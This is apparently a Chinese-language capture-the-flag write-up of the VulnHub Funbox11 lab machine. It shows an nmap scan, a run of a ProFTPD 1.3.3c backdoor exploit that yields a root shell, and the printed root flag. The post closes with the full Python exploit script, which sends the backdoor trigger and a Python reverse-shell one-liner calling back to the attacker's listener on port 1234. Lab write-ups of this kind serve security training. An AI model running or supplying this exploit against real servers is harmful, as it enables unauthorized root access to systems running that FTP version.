---
date: 2023-07-26T13:07:33+08:00
title : 'VulnHub-Funbox11'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.93 scan initiated Wed Jul 26 09:28:10 2023 as: nmap -sT -sC -sV -O -A -p21,22,25,80,110,139,143,445 -o nmap_details.txt 192.168.56.108
Nmap scan report for 192.168.56.108
Host is up (0.0025s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         ProFTPD 1.3.3c
22/tcp  open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 a60e30353bef4344f51cd7c658640992 (RSA)
|   256 c2d8bd62bf138928f861e0a6c4f7a5bf (ECDSA)
|_  256 12606e58eef2bd9cffb03505830871b8 (ED25519)
25/tcp  open  smtp        Postfix smtpd
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=funbox11
| Not valid before: 2021-07-19T16:52:14
|_Not valid after:  2031-07-17T16:52:14
|_smtp-commands: funbox11, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN
80/tcp  open  http        Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-generator: WordPress 5.7.2
|_http-title: Funbox: Scriptkiddie
110/tcp open  pop3        Dovecot pop3d
|_pop3-capabilities: CAPA RESP-CODES PIPELINING SASL TOP UIDL AUTH-RESP-CODE
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
143/tcp open  imap        Dovecot imapd
|_imap-capabilities: LOGINDISABLEDA0001 ID IMAP4rev1 have SASL-IR more IDLE post-login ENABLE LOGIN-REFERRALS capabilities OK listed LITERAL+ Pre-login
445/tcp open  netbios-ssn Samba smbd 4.3.11-Ubuntu (workgroup: WORKGROUP)
MAC Address: 08:00:27:46:8C:8B (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop
Service Info: Hosts:  funbox11, FUNBOX11; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_clock-skew: mean: -40m01s, deviation: 1h09m16s, median: -2s
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.3.11-Ubuntu)
|   Computer name: funbox11
|   NetBIOS computer name: FUNBOX11\x00
|   Domain name: \x00
|   FQDN: funbox11
|_  System time: 2023-07-26T15:28:37+02:00
|_nbstat: NetBIOS name: FUNBOX11, NetBIOS user: <unknown>, NetBIOS MAC: 000000000000 (Xerox)
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time:
|   date: 2023-07-26T13:28:37
|_  start_date: N/A
| smb2-security-mode:
|   311:
|_    Message signing enabled but not required

https://github.com/shafdo/ProFTPD-1.3.3c-Backdoor_Command_Execution_Automated_Script
```

下载脚本并利用（左附利用源码）

```text
#python proFTPD_1.3.3c_exploit.py 192.168.0.128 192.168.0.134 21
/\/\/\/\ Starting Handler /\/\/\/\/

listening on [any] 1234 ...
[+] Sending payload
[+] Activating the backdoor

connect to [192.168.0.128] from (UNKNOWN) [192.168.0.134] 50680
/bin/sh: 0: can't access tty; job control turned off

# whoami
root
```

发现直接是root用户

```text
# cat root.txt
$$$$$$$$\                  $$\
$$  _____|                 $$ |
$$ |   $$\   $$\ $$$$$$$\  $$$$$$$\   $$$$$$\  $$\   $$\ $$\
$$$$$\ $$ |  $$ |$$  __$$\ $$  __$$\ $$  __$$\ \$$\ $$  |\__|
$$  __|$$ |  $$ |$$ |  $$ |$$ |  $$ |$$ /  $$ | \$$$$  /
$$ |   $$ |  $$ |$$ |  $$ |$$ |  $$ |$$ |  $$ | $$  $$<  $$\
$$ |   \$$$$$$  |$$ |  $$ |$$$$$$$  |\$$$$$$  |$$  /\$$\ \__|
\__|    \______/ \__|  \__|\_______/  \______/ \__/  \__|



 $$$$$$\                      $$\            $$\     $$\       $$\       $$\       $$\ $$\
$$  __$$\                     \__|           $$ |    $$ |      \__|      $$ |      $$ |\__|
$$ /  \__| $$$$$$$\  $$$$$$\  $$\  $$$$$$\ $$$$$$\   $$ |  $$\ $$\  $$$$$$$ | $$$$$$$ |$$\  $$$$$$\
\$$$$$$\  $$  _____|$$  __$$\ $$ |$$  __$$\\_$$  _|  $$ | $$  |$$ |$$  __$$ |$$  __$$ |$$ |$$  __$$\
 \____$$\ $$ /      $$ |  \__|$$ |$$ /  $$ | $$ |    $$$$$$  / $$ |$$ /  $$ |$$ /  $$ |$$ |$$$$$$$$ |
$$\   $$ |$$ |      $$ |      $$ |$$ |  $$ | $$ |$$\ $$  _$$<  $$ |$$ |  $$ |$$ |  $$ |$$ |$$   ____|
\$$$$$$  |\$$$$$$$\ $$ |      $$ |$$$$$$$  | \$$$$  |$$ | \$$\ $$ |\$$$$$$$ |\$$$$$$$ |$$ |\$$$$$$$\
 \______/  \_______|\__|      \__|$$  ____/   \____/ \__|  \__|\__| \_______| \_______|\__| \_______|
                                  $$ |
                                  $$ |
                                  \__|

Please, tweet this to: @0815R2d2
Thank you...
```

---

```text
 proFTPD_1.3.3c_exploit.py：

import socket
import sys
import time
import subprocess
from threading import Thread
from termcolor import cprint


class Main():
    def __init__(self):
        try:
            self.lhost = sys.argv[1]
            self.rhost = sys.argv[2]
            try:
                self.rport = int(sys.argv[3])
            except:
                self.rport = 21

        except:
            self.help()

        try:
            Thread(target=self.exploit, args=("Thread-1",)).start()
            Thread(target=self.shell, args=("Thread-2",)).start()

        except:
            self.error()


    def exploit(self, threadName):
        time.sleep(2)
        cprint("[+] Sending payload",color="green")
        s = socket.socket()
        s.connect((self.rhost,self.rport))
        greeting = s.recv(1024).decode("utf-8")
        cprint("[+] Activating the backdoor\n",color="green")

        time.sleep(2)
        s.send("HELP ACIDBITCHEZ\n".encode())
        time.sleep(2)

        cmd = 'python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{}",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);\'\n'.format(self.lhost)
        s.send(cmd.encode())
        s.close()


    def shell(self, threadName):
        cprint("/\/\/\/\ Starting Handler /\/\/\/\/\n", color="green")
        subprocess.call("nc -lvnp 1234", shell=True)


    def error(self):
        cprint('''
ERROR
=====

> Make sure you have submit the correct arguments
> Target may not be vulnerable
            ''',color="red")

        self.help()

    def help(self):
        cprint('''
USAGE:

    python3 proFTPD_1.3.3c_exploit.py <Attacker-IP> <Target-IP> <Target Port (Optional)>

Note: If Target-Port argumant is empty port 21 will be used by default.


( Created By ) => { Shafdo }
        ''',color="white")
        sys.exit()


if __name__ == "__main__":
    main = Main()
```
